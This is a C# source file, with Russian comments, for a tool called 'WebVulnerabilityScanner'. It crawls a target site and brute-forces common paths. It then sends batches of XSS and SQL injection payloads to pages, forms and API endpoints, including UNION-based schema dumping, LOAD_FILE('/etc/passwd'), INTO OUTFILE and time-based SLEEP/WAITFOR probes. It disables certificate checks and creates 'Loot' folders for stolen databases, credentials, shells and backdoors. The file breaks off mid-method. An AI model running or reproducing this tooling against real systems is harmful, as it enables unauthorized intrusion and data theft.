using System;
using System.Collections.Generic;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.Sockets;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.IO;
using System.Diagnostics;
using System.Security.Cryptography;

namespace WebVulnerabilityScanner
{
    public class ScannerEngine
    {
        private HttpClient _httpClient;
        private CancellationTokenSource _cts;
        
        private static readonly SemaphoreSlim _httpSemaphore = new SemaphoreSlim(50); // 50 параллельных запросов
        private static readonly SemaphoreSlim _portSemaphore = new SemaphoreSlim(200); // 200 параллельных портов
        private static readonly SemaphoreSlim _fileSemaphore = new SemaphoreSlim(10); // 10 файлов одновременно
        
        public event Action<string> OnLog;
        public event Action<Vulnerability> OnVulnFound;
        public event Action<string> OnAttackProgress;
        public event Action<BackdoorCommandResult> OnBackdoorResult;

        // ==================== СТАТИСТИКА ====================
        public int TotalAttacks { get; private set; } = 0;
        public int SuccessfulAttacks { get; private set; } = 0;
        public List<HackedData> HackedDataList { get; private set; } = new List<HackedData>();
        public List<ShellInfo> UploadedShells { get; private set; } = new List<ShellInfo>();
        public List<BackdoorInfo> ActiveBackdoors { get; private set; } = new List<BackdoorInfo>();
        public Dictionary<string, object> ExtractedDatabases { get; private set; } = new Dictionary<string, object>();

        // ==================== КЛАССЫ ДАННЫХ ====================
        public class HackedData
        {
            public string Type { get; set; }
            public string Data { get; set; }
            public string Source { get; set; }
            public DateTime Time { get; set; }
            public string FilePath { get; set; }
            public Dictionary<string, string> Metadata { get; set; } = new Dictionary<string, string>();
        }
        public class ShellInfo
        {
            public string Url { get; set; }
            public string Type { get; set; } // PHP, ASP, JSP, PY
            public string Path { get; set; }
            public DateTime UploadTime { get; set; }
            public bool IsWorking { get; set; }
            public string Password { get; set; }
            public List<string> AvailableCommands { get; set; } = new List<string>();
        }

        public class BackdoorInfo
        {
            public string Url { get; set; }
            public string Type { get; set; } // PHP, ASPX, JSP, CUSTOM
            public string Password { get; set; }
            public bool IsActive { get; set; }
            public DateTime ConnectedTime { get; set; }
            public string System { get; set; }
            public string User { get; set; }
            public string Hostname { get; set; }
            public string CurrentDirectory { get; set; }
            public bool IsRoot { get; set; }
            public List<string> CommandHistory { get; set; } = new List<string>();
            public Dictionary<string, string> Environment { get; set; } = new Dictionary<string, string>();
        }

        public class BackdoorCommandResult
        {
            public string Command { get; set; }
            public string Output { get; set; }
            public string Error { get; set; }
            public int ExitCode { get; set; }
            public double ExecutionTime { get; set; }
            public bool Success { get; set; }
            public string NewDirectory { get; set; }
            public List<string> Files { get; set; } = new List<string>();
        }

        // ==================== КОНСТРУКТОР ====================
        public ScannerEngine()
        {
            var handler = new HttpClientHandler
            {
                AllowAutoRedirect = true,
                UseCookies = true,
                CookieContainer = new CookieContainer(),
                ServerCertificateCustomValidationCallback = (a, b, c, d) => true,
                AutomaticDecompression = DecompressionMethods.GZip | DecompressionMethods.Deflate | DecompressionMethods.Brotli,
                MaxConnectionsPerServer = 50,
                UseProxy = false
            };
            
            _httpClient = new HttpClient(handler);
            _httpClient.Timeout = TimeSpan.FromSeconds(30);
            _httpClient.DefaultRequestHeaders.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36");
            _httpClient.DefaultRequestHeaders.Add("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8");
            _httpClient.DefaultRequestHeaders.Add("Accept-Language", "en-US,en;q=0.5");
            _httpClient.DefaultRequestHeaders.Add("Accept-Encoding", "gzip, deflate, br");
            _httpClient.DefaultRequestHeaders.Add("Connection", "keep-alive");
            _httpClient.DefaultRequestHeaders.Add("Upgrade-Insecure-Requests", "1");

            // Создаем папки для сохранения
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Databases"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Files"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Shells"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Backdoors"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Commands"));
            Directory.CreateDirectory(Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Credentials"));
        }
        

        public void SetProxy(IWebProxy proxy)
        {
            var handler = new HttpClientHandler
            {
                Proxy = proxy,
                UseProxy = proxy != null,
                AllowAutoRedirect = true,
                UseCookies = true,
                CookieContainer = new CookieContainer(),
                ServerCertificateCustomValidationCallback = (a, b, c, d) => true,
                AutomaticDecompression = DecompressionMethods.GZip | DecompressionMethods.Deflate,
                MaxConnectionsPerServer = 50
            };
            
            _httpClient?.Dispose();
            _httpClient = new HttpClient(handler);
            _httpClient.Timeout = TimeSpan.FromSeconds(30);
        }

        // ==================== ОСНОВНОЕ СКАНИРОВАНИЕ ====================
        public async Task<List<Vulnerability>> ScanWebsiteAsync(string url, List<string> scanTypes)
        {
            _cts = new CancellationTokenSource();
            var vulns = new List<Vulnerability>();
            var token = _cts.Token;
            
            OnLog?.Invoke($"╔══════════════════════════════════════════════╗");
            OnLog?.Invoke($"║     🚀 ТОТАЛЬНОЕ СКАНИРОВАНИЕ {url}     ║");
            OnLog?.Invoke($"╚══════════════════════════════════════════════╝");
            
            try
            {
                OnLog?.Invoke($"📡 Проверка доступности...");
                var testResponse = await _httpClient.GetAsync(url, token);
                OnLog?.Invoke($"✅ Сайт доступен (код: {(int)testResponse.StatusCode})");
                
                OnLog?.Invoke($"🔗 Поиск всех страниц и эндпоинтов...");
                var pages = await GetAllPagesAsync(url);
                OnLog?.Invoke($"📄 Найдено страниц: {pages.Count}");
                
                OnLog?.Invoke($"📝 Поиск всех форм и параметров...");
                var forms = await GetAllFormsAsync(url, pages, token);
                OnLog?.Invoke($"📋 Найдено форм: {forms.Count}");
                
                OnLog?.Invoke($"🔍 Поиск скрытых параметров...");
                var hiddenParams = await DiscoverHiddenParametersAsync(pages, token);
                OnLog?.Invoke($"🎯 Найдено скрытых параметров: {hiddenParams.Count}");
                
                OnLog?.Invoke($"🌐 Поиск API эндпоинтов...");
                var apiEndpoints = await DiscoverApiEndpointsAsync(pages, token);
                OnLog?.Invoke($"📡 Найдено API: {apiEndpoints.Count}");
                
                var scanTasks = new List<Task<List<Vulnerability>>>();
                
                foreach (var type in scanTypes)
                {
                    if (token.IsCancellationRequested) break;
                    
                    OnLog?.Invoke($"▶️ Запуск {type}");
                    
                    switch (type)
                    {
                        case "XSS": 
                            scanTasks.Add(Task.Run(() => ScanXSS(pages, forms, hiddenParams, token), token)); 
                            break;
                        case "SQL": 
                            scanTasks.Add(Task.Run(() => ScanSQLInjection(pages, forms, hiddenParams, apiEndpoints, token), token)); 
                            break;
                        case "LFI": 
                            scanTasks.Add(Task.Run(() => ScanLFI(pages, hiddenParams, token), token)); 
                            break;
                        case "RFI": 
                            scanTasks.Add(Task.Run(() => ScanRFI(pages, hiddenParams, token), token)); 
                            break;
                        case "SSRF": 
                            scanTasks.Add(Task.Run(() => ScanSSRF(pages, hiddenParams, token), token)); 
                            break;
                        case "XXE": 
                            scanTasks.Add(Task.Run(() => ScanXXE(pages, token), token)); 
                            break;
                        case "CMD": 
                            scanTasks.Add(Task.Run(() => ScanCommandInjection(pages, hiddenParams, token), token)); 
                            break;
                        case "Redirect": 
                            scanTasks.Add(Task.Run(() => ScanOpenRedirect(pages, hiddenParams, token), token)); 
                            break;
                        case "PathTraversal": 
                            scanTasks.Add(Task.Run(() => ScanPathTraversal(pages, hiddenParams, token), token)); 
                            break;
                        case "CORS": 
                            scanTasks.Add(Task.Run(() => ScanCORS(url, token), token)); 
                            break;
                        case "CSRF": 
                            scanTasks.Add(Task.Run(() => ScanCSRF(pages, forms, token), token)); 
                            break;
                        case "LDAP": 
                            scanTasks.Add(Task.Run(() => ScanLDAP(pages, hiddenParams, token), token)); 
                            break;
                        case "XPath": 
                            scanTasks.Add(Task.Run(() => ScanXPath(pages, hiddenParams, token), token)); 
                            break;
                        case "NoSQL": 
                            scanTasks.Add(Task.Run(() => ScanNoSQL(pages, hiddenParams, token), token)); 
                            break;
                        case "BlindXXE": 
                            scanTasks.Add(Task.Run(() => ScanBlindXXE(pages, token), token)); 
                            break;
                        case "Deserialization": 
                            scanTasks.Add(Task.Run(() => ScanDeserialization(pages, hiddenParams, token), token)); 
                            break;
                        case "Upload": 
                            scanTasks.Add(Task.Run(() => ScanFileUpload(url, token), token)); 
                            break;
                        case "Ports": 
                            scanTasks.Add(Task.Run(() => ScanAllPorts(url, token), token)); 
                            break;
                        case "Headers": 
                            scanTasks.Add(Task.Run(() => ScanHeaders(url, token), token)); 
                            break;
                        case "SSTI": 
                            scanTasks.Add(Task.Run(() => ScanSSTI(pages, hiddenParams, token), token)); 
                            break;
                        case "CRLF": 
                            scanTasks.Add(Task.Run(() => ScanCRLF(pages, hiddenParams, token), token)); 
                            break;
                        case "SQLi-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindSQL(pages, hiddenParams, token), token)); 
                            break;
                        case "LDAP-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindLDAP(pages, hiddenParams, token), token)); 
                            break;
                        case "XPath-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindXPath(pages, hiddenParams, token), token)); 
                            break;
                        case "NoSQL-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindNoSQL(pages, hiddenParams, token), token)); 
                            break;
                        case "XXE-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindXXE(pages, token), token)); 
                            break;
                        case "OpenRedirect-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindOpenRedirect(pages, hiddenParams, token), token)); 
                            break;
                        case "Command-Blind": 
                            scanTasks.Add(Task.Run(() => ScanBlindCommand(pages, hiddenParams, token), token)); 
                            break;
                    }
                }

                if (scanTasks.Any())
                {
                    var results = await Task.WhenAll(scanTasks);
                    foreach (var result in results)
                    {
                        vulns.AddRange(result);
                    }
                }
                
                OnLog?.Invoke($"╔══════════════════════════════════════════════╗");
                OnLog?.Invoke($"║     ✅ СКАНИРОВАНИЕ ЗАВЕРШЕНО               ║");
                OnLog?.Invoke($"║     🎯 Найдено уязвимостей: {vulns.Count,-10}        ║");
                OnLog?.Invoke($"╚══════════════════════════════════════════════╝");
            }
            catch (Exception ex)
            {
                OnLog?.Invoke($"❌ ОШИБКА: {ex.Message}");
            }
            
            return vulns;
        }

        // ==================== ПОЛУЧЕНИЕ ВСЕХ СТРАНИЦ ====================
        private async Task<List<string>> GetAllPagesAsync(string baseUrl)
        {
            var pages = new HashSet<string> { baseUrl };
            var queue = new Queue<string>();
            queue.Enqueue(baseUrl);
            
            var baseUri = new Uri(baseUrl);
            var host = baseUri.Host;
            
            var wordlists = new[]
            {
                "admin", "login", "wp-admin", "administrator", "user", "users",
                "api", "v1", "v2", "v3", "rest", "graphql",
                "backup", "backups", "old", "new", "test", "tests",
                "upload", "uploads", "download", "downloads", "files",
                "images", "img", "css", "js", "static", "assets",
                "config", "configuration", "settings", "setup", "install",
                "db", "database", "sql", "mysql", "phpmyadmin", "adminer",
                "phpinfo", "info", "status", "health", "metrics",
                "debug", "dev", "development", "stage", "staging",
                "private", "secret", "hidden", "internal", "restricted"
            };

            var tasks = new List<Task>();
            
            // Сначала парсим HTML
            try
            {
                var html = await _httpClient.GetStringAsync(baseUrl);
                var linkMatches = Regex.Matches(html, @"(?:href|src|action)=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                
                foreach (Match m in linkMatches)
                {
                    var link = m.Groups[1].Value;
                    if (string.IsNullOrWhiteSpace(link) || link.StartsWith("#") || link.StartsWith("javascript:"))
                        continue;
                    
                    try
                    {
                        string fullUrl = NormalizeUrl(link, baseUrl, baseUri, host);
                        if (!string.IsNullOrEmpty(fullUrl) && !pages.Contains(fullUrl))
                        {
                            pages.Add(fullUrl);
                            queue.Enqueue(fullUrl);
                        }
                    }
                    catch { }
                }
            }
            catch { }

            // Потом брутфорсим популярные пути
            foreach (var word in wordlists)
            {
                var testUrl = $"{baseUri.Scheme}://{host}/{word}";
                if (!pages.Contains(testUrl))
                {
                    pages.Add(testUrl);
                    queue.Enqueue(testUrl);
                }
                
                testUrl = $"{baseUri.Scheme}://{host}/{word}/";
                if (!pages.Contains(testUrl))
                {
                    pages.Add(testUrl);
                    queue.Enqueue(testUrl);
                }
            }

            // Рекурсивно собираем ссылки
            int maxPages = 200;
            int processed = 0;
            
            while (queue.Count > 0 && processed < maxPages)
            {
                var currentBatch = new List<string>();
                while (queue.Count > 0 && currentBatch.Count < 10)
                {
                    currentBatch.Add(queue.Dequeue());
                }

                var batchTasks = new List<Task>();
                foreach (var page in currentBatch)
                {
                    batchTasks.Add(Task.Run(async () =>
                    {
                        try
                        {
                            var html = await _httpClient.GetStringAsync(page);
                            var matches = Regex.Matches(html, @"(?:href|src|action)=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                            
                            foreach (Match m in matches)
                            {
                                var link = m.Groups[1].Value;
                                if (string.IsNullOrWhiteSpace(link) || link.StartsWith("#") || link.StartsWith("javascript:"))
                                    continue;
                                
                                try
                                {
                                    string fullUrl = NormalizeUrl(link, baseUrl, baseUri, host);
                                    if (!string.IsNullOrEmpty(fullUrl) && !pages.Contains(fullUrl) && pages.Count < maxPages)
                                    {
                                        lock (pages)
                                        {
                                            if (!pages.Contains(fullUrl))
                                            {
                                                pages.Add(fullUrl);
                                                queue.Enqueue(fullUrl);
                                            }
                                        }
                                    }
                                }
                                catch { }
                            }
                        }
                        catch { }
                    }));
                }
                
                await Task.WhenAll(batchTasks);
                processed += currentBatch.Count;
            }

            return pages.ToList();
        }

        private string NormalizeUrl(string url, string baseUrl, Uri baseUri, string host)
        {
            if (url.StartsWith("http"))
            {
                return url.Contains(host) ? url : null;
            }
            else if (url.StartsWith("//"))
            {
                return $"{baseUri.Scheme}:{url}";
            }
            else if (url.StartsWith("/"))
            {
                return $"{baseUri.Scheme}://{host}{url}";
            }
            else if (url.StartsWith("?"))
            {
                return baseUrl + url;
            }
            else if (!url.Contains("://"))
            {
                if (baseUrl.EndsWith("/"))
                    return baseUrl + url;
                else
                    return baseUrl + "/" + url;
            }
            return null;
        }

        // ==================== ПОЛУЧЕНИЕ ВСЕХ ФОРМ ====================
        private async Task<List<FormInfo>> GetAllFormsAsync(string baseUrl, List<string> pages, CancellationToken token)
        {
            var forms = new List<FormInfo>();
            var tasks = new List<Task>();
            var lockObj = new object();
            
            foreach (var page in pages.Take(100))
            {
                if (token.IsCancellationRequested) break;
                
                tasks.Add(Task.Run(async () =>
                {
                    try
                    {
                        var html = await _httpClient.GetStringAsync(page);
                        var formMatches = Regex.Matches(html, @"<form.*?</form>", 
                            RegexOptions.IgnoreCase | RegexOptions.Singleline);
                        
                        foreach (Match formMatch in formMatches)
                        {
                            var form = new FormInfo
                            {
                                Action = "",
                                Method = "GET",
                                Inputs = new List<InputInfo>(),
                                Textareas = new List<TextareaInfo>(),
                                Selects = new List<SelectInfo>(),
                                Buttons = new List<ButtonInfo>(),
                                FullHtml = formMatch.Value,
                                PageUrl = page
                            };
                            
                            // Action
                            var actionMatch = Regex.Match(formMatch.Value, @"action=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                            if (actionMatch.Success)
                            {
                                var action = actionMatch.Groups[1].Value;
                                if (action.StartsWith("http"))
                                    form.Action = action;
                                else if (action.StartsWith("/"))
                                    form.Action = new Uri(baseUrl).GetLeftPart(UriPartial.Authority) + action;
                                else if (action.StartsWith("?"))
                                    form.Action = page + action;
                                else
                                    form.Action = page + (page.EndsWith("/") ? "" : "/") + action;
                            }
                            else
                            {
                                form.Action = page;
                            }
                            
                            // Method
                            var methodMatch = Regex.Match(formMatch.Value, @"method=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                            if (methodMatch.Success)
                                form.Method = methodMatch.Groups[1].Value.ToUpper();
                            
                            // Inputs
                            var inputMatches = Regex.Matches(formMatch.Value, @"<input.*?name=[""']([^""']*)[""'].*?>", RegexOptions.IgnoreCase);
                            foreach (Match inputMatch in inputMatches)
                            {
                                var input = new InputInfo { Name = inputMatch.Groups[1].Value };
                                
                                var typeMatch = Regex.Match(inputMatch.Value, @"type=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                                if (typeMatch.Success)
                                    input.Type = typeMatch.Groups[1].Value;
                                
                                var valueMatch = Regex.Match(inputMatch.Value, @"value=[""']([^""']*)[""']", RegexOptions.IgnoreCase);
                                if (valueMatch.Success)
                                    input.Value = valueMatch.Groups[1].Value;
                                
                                form.Inputs.Add(input);
                            }
                            
                            // Textareas
                            var textareaMatches = Regex.Matches(formMatch.Value, @"<textarea.*?name=[""']([^""']*)[""'].*?>", RegexOptions.IgnoreCase);
                            foreach (Match taMatch in textareaMatches)
                            {
                                form.Textareas.Add(new TextareaInfo { Name = taMatch.Groups[1].Value });
                            }
                            
                            // Selects
                            var selectMatches = Regex.Matches(formMatch.Value, @"<select.*?name=[""']([^""']*)[""'].*?>", RegexOptions.IgnoreCase);
                            foreach (Match selectMatch in selectMatches)
                            {
                                form.Selects.Add(new SelectInfo { Name = selectMatch.Groups[1].Value });
                            }
                            
                            // Buttons
                            var buttonMatches = Regex.Matches(formMatch.Value, @"<button.*?name=[""']([^""']*)[""'].*?>", RegexOptions.IgnoreCase);
                            foreach (Match buttonMatch in buttonMatches)
                            {
                                form.Buttons.Add(new ButtonInfo { Name = buttonMatch.Groups[1].Value });
                            }
                            
                            if (form.Inputs.Any() || form.Textareas.Any() || form.Selects.Any())
                            {
                                lock (lockObj)
                                {
                                    forms.Add(form);
                                }
                            }
                        }
                    }
                    catch { }
                }, token));
            }
            
            await Task.WhenAll(tasks);
            return forms;
        }

        // ==================== ПОИСК СКРЫТЫХ ПАРАМЕТРОВ ====================
        private async Task<List<string>> DiscoverHiddenParametersAsync(List<string> pages, CancellationToken token)
        {
            var parameters = new HashSet<string>();
            var commonParams = new[]
            {
                "id", "page", "file", "path", "url", "redirect", "return", "next",
                "data", "json", "xml", "format", "callback", "action", "method",
                "user", "username", "pass", "password", "email", "name", "title",
                "debug", "test", "dev", "admin", "root", "system", "command",
                "cmd", "exec", "run", "execute", "shell", "code", "input",
                "search", "query", "q", "s", "keywords", "term", "filter",
                "order", "sort", "limit", "offset", "start", "end", "count",
                "token", "auth", "key", "api", "version", "lang", "locale"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages.Take(50))
            {
                tasks.Add(Task.Run(async () =>
                {
                    try
                    {
                        var html = await _httpClient.GetStringAsync(page);
                        
                        // Ищем параметры в JS
                        var jsMatches = Regex.Matches(html, @"(?:var|let|const)\s+(\w+)\s*=", RegexOptions.IgnoreCase);
                        foreach (Match m in jsMatches)
                        {
                            lock (lockObj) parameters.Add(m.Groups[1].Value);
                        }
                        
                        // Ищем параметры в data-атрибутах
                        var dataMatches = Regex.Matches(html, @"data-(\w+)=", RegexOptions.IgnoreCase);
                        foreach (Match m in dataMatches)
                        {
                            lock (lockObj) parameters.Add(m.Groups[1].Value);
                        }
                        
                        // Ищем параметры в JSON
                        var jsonMatches = Regex.Matches(html, @"""(\w+)"":", RegexOptions.IgnoreCase);
                        foreach (Match m in jsonMatches)
                        {
                            lock (lockObj) parameters.Add(m.Groups[1].Value);
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            
            foreach (var param in commonParams)
            {
                parameters.Add(param);
            }

            return parameters.ToList();
        }

        // ==================== ПОИСК API ЭНДПОИНТОВ ====================
        private async Task<List<string>> DiscoverApiEndpointsAsync(List<string> pages, CancellationToken token)
        {
            var endpoints = new HashSet<string>();
            
            var patterns = new[]
            {
                @"api\/[\w\/-]+",
                @"v\d+\/[\w\/-]+",
                @"rest\/[\w\/-]+",
                @"graphql",
                @"\/graphql",
                @"\/api",
                @"\/rest",
                @"\/service",
                @"\/services",
                @"\/soap",
                @"\/xmlrpc"
            };

            foreach (var page in pages)
            {
                foreach (var pattern in patterns)
                {
                    var matches = Regex.Matches(page, pattern, RegexOptions.IgnoreCase);
                    foreach (Match m in matches)
                    {
                        endpoints.Add(m.Value);
                    }
                }
            }

            return endpoints.ToList();
        }

        // ==================== XSS СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanXSS(List<string> pages, List<FormInfo> forms, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[] 
            {
                "<script>alert('XSS')</script>",
                "\"><script>alert('XSS')</script>",
                "'><script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "javascript:alert('XSS')",
                "\" onmouseover=\"alert('XSS')\"",
                "';alert('XSS');//",
                "<body onload=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')>",
                "<math href=javascript:alert('XSS')>click</math>",
                "<link rel=import href=javascript:alert('XSS')>",
                "<details open ontoggle=alert('XSS')>",
                "<input onfocus=alert('XSS') autofocus>",
                "{{constructor.constructor('alert(1)')()}}",
                "${alert(1)}",
                "{{alert(1)}}",
                "<scr<script>ipt>alert(1)</scr<script>ipt>",
                "<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>",
                "javascript:/*--></script></script></title></style>alert(1)</script>"
            };

            var tasks = new List<Task>();
            var lockObj = new object();
            var parameters = hiddenParams.Concat(new[] { "q", "s", "search", "query", "name", "user", "comment", "text", "message" }).ToList();

            // URL параметры
            foreach (var page in pages)
            {
                foreach (var param in parameters.Take(5))
                {
                    foreach (var payload in payloads.Take(3))
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();
                                
                                if (content.Contains(payload) && !content.Contains("&lt;") && !content.Contains("&gt;") && !content.Contains("&amp;"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "XSS",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "High",
                                        Description = "Reflected XSS - код выполняется в браузере",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            // Формы
            foreach (var form in forms)
            {
                foreach (var payload in payloads.Take(2))
                {
                    if (token.IsCancellationRequested) break;
                    
                    tasks.Add(Task.Run(async () =>
                    {
                        try
                        {
                            var content = new FormUrlEncodedContent(
                                form.Inputs.Select(i => new KeyValuePair<string, string>(i.Name, payload))
                            );
                            
                            HttpResponseMessage response;
                            if (form.Method == "POST")
                            {
                                response = await _httpClient.PostAsync(form.Action, content, token);
                            }
                            else
                            {
                                var query = string.Join("&", form.Inputs.Select(i => $"{i.Name}={Uri.EscapeDataString(payload)}"));
                                response = await _httpClient.GetAsync($"{form.Action}?{query}", token);
                            }
                            
                            var responseContent = await response.Content.ReadAsStringAsync();
                            if (responseContent.Contains(payload) && !responseContent.Contains("&lt;"))
                            {
                                var vuln = new Vulnerability
                                {
                                    Type = "XSS in Form",
                                    Url = form.Action,
                                    Parameter = string.Join(", ", form.Inputs.Select(i => i.Name)),
                                    Severity = "High",
                                    Description = "XSS через форму",
                                    Payload = payload
                                };
                                
                                lock (lockObj)
                                {
                                    vulns.Add(vuln);
                                    OnVulnFound?.Invoke(vuln);
                                }
                            }
                        }
                        catch { }
                    }, token));
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== SQL INJECTION СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanSQLInjection(List<string> pages, List<FormInfo> forms, List<string> hiddenParams, List<string> apiEndpoints, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "'", "\"", "';", "\" --", "' OR '1'='1", "' OR '1'='1' --", 
                "' OR '1'='1' #", "' OR 1=1--", "\" OR 1=1--", "1' AND '1'='1",
                "1' AND '1'='2", "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--", "' UNION SELECT @@version,null--",
                "' UNION SELECT table_name,null FROM information_schema.tables--",
                "' UNION SELECT column_name,null FROM information_schema.columns--",
                "' AND SLEEP(3)--", "'; WAITFOR DELAY '00:00:03'--",
                "' OR SLEEP(3)=0--", "1' AND SLEEP(3)--",
                "' UNION SELECT LOAD_FILE('/etc/passwd'),null--",
                "' INTO OUTFILE '/tmp/test.txt'--"
            };

            var errorPatterns = new[]
            {
                "SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL", "SQLite", 
                "Unclosed quotation mark", "Microsoft OLE DB", "ODBC", "JDBC",
                "mysqli_error", "mysql_error", "pg_query", "sqlite3_",
                "Warning: mysql_", "Division by zero", "Unclosed string",
                "You have an error in your SQL syntax",
                "supplied argument is not a valid MySQL",
                "Unknown column", "Table '.*?' doesn't exist",
                "Duplicate entry", "Incorrect syntax near"
            };

            var tasks = new List<Task>();
            var lockObj = new object();
            var parameters = hiddenParams.Concat(new[] { "id", "page", "user", "name", "cat", "category", "product", "article" }).ToList();

            // Сканируем страницы
            foreach (var page in pages)
            {
                foreach (var param in parameters.Take(3))
                {
                    foreach (var payload in payloads.Take(5))
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var startTime = DateTime.Now;
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();
                                var endTime = DateTime.Now;

                                // Error based
                                foreach (var error in errorPatterns)
                                {
                                    if (Regex.IsMatch(content, error, RegexOptions.IgnoreCase))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "SQL Injection",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "Critical",
                                            Description = $"SQL ошибка: {error}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }

                                // Time based
                                if ((endTime - startTime).TotalSeconds > 2.5 && (payload.Contains("SLEEP") || payload.Contains("WAITFOR")))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "SQL Injection (Time Based)",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Time-based SQL инъекция",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }

                                // Boolean based
                                if (payload.Contains("AND") || payload.Contains("OR"))
                                {
                                    var trueUrl = testUrl.Replace("'2'", "'1'").Replace("'2'", "'1'");
                                    var falseUrl = testUrl.Replace("'1'='1", "'1'='2").Replace("1=1", "1=2");
                                    
                                    try
                                    {
                                        var trueResponse = await _httpClient.GetAsync(trueUrl, token);
                                        var trueContent = await trueResponse.Content.ReadAsStringAsync();
                                        var falseResponse = await _httpClient.GetAsync(falseUrl, token);
                                        var falseContent = await falseResponse.Content.ReadAsStringAsync();
                                        
                                        if (trueContent.Length != falseContent.Length)
                                        {
                                            var vuln = new Vulnerability
                                            {
                                                Type = "SQL Injection (Boolean Based)",
                                                Url = page,
                                                Parameter = param,
                                                Severity = "Critical",
                                                Description = "Boolean-based SQL инъекция",
                                                Payload = payload
                                            };
                                            
                                            lock (lockObj)
                                            {
                                                vulns.Add(vuln);
                                                OnVulnFound?.Invoke(vuln);
                                            }
                                        }
                                    }
                                    catch { }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            // Сканируем API
            foreach (var api in apiEndpoints)
            {
                foreach (var payload in payloads.Take(3))
                {
                    tasks.Add(Task.Run(async () =>
                    {
                        try
                        {
                            var jsonPayload = $"{{\"id\":\"{payload}\"}}";
                            var content = new StringContent(jsonPayload, Encoding.UTF8, "application/json");
                            var response = await _httpClient.PostAsync(api, content, token);
                            var responseContent = await response.Content.ReadAsStringAsync();

                            foreach (var error in errorPatterns)
                            {
                                if (Regex.IsMatch(responseContent, error, RegexOptions.IgnoreCase))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "SQL Injection in API",
                                        Url = api,
                                        Parameter = "JSON Body",
                                        Severity = "Critical",
                                        Description = $"SQL ошибка в API: {error}",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                    return;
                                }
                            }
                        }
                        catch { }
                    }, token));
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== BLIND SQL СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanBlindSQL(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "' AND (SELECT * FROM (SELECT(SLEEP(2)))a)--",
                "' AND SLEEP(2)--",
                "'; WAITFOR DELAY '00:00:02'--",
                "' OR SLEEP(2)=0--",
                "1' AND SLEEP(2)--"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                foreach (var param in hiddenParams.Take(3))
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
